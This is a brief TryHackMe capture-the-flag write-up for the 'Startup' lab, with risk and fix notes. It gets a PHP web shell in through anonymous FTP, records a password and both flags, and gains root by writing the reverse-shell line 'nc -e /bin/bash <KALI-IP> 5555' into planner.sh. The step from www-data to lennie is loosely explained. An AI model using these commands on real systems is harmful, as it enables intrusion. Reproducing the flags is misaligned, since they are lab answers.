Startup - TryHackMe
Target: 10.114.161.200
Lab: TryHackMe - Training Only

Found
FTP anonymous login, writable folder ftp
Web directory /files/ exposes FTP folder via HTTP
www-data -> lennie via sudo + planner.sh
lennie -> root via sudo planner.sh
Proof
1. FTP Anonymous + Upload
ftp 10.114.161.200
# user: anonymous
cd ftp
put shell.phtml
gobuster found:

/files/ (Status: 301)
File accessible at:

http://10.114.161.200/files/ftp/shell.phtml
Listener:

nc -lvnp 6668
Result: shell as www-data

shell

2. www-data -> lennie
sudo -l
# password for www-data: c4ntg3t3n0ughsp1c3


User flag:
THM{03ce3d619b80ccbfb3b7fc81e46c0e79}


3. lennie -> root
planner.sh runs as root via sudo.

echo 'nc -e /bin/bash <KALI-IP> 5555' > /home/lennie/scripts/planner.sh
chmod +x /home/lennie/scripts/planner.sh
sudo /home/lennie/scripts/planner.sh
Result:

whoami
# root
cat /root/root.txt
# THM{f963aaa6a430f210222158ae15c3d76d}
root

Risk
Anonymous FTP write + web access = RCE as www-data
Weak sudo config = privesc to root
Fix
Disable anonymous FTP
Don't expose FTP folder via web
Don't allow planner.sh to run as root via sudo
Use strong passwords, least privilege
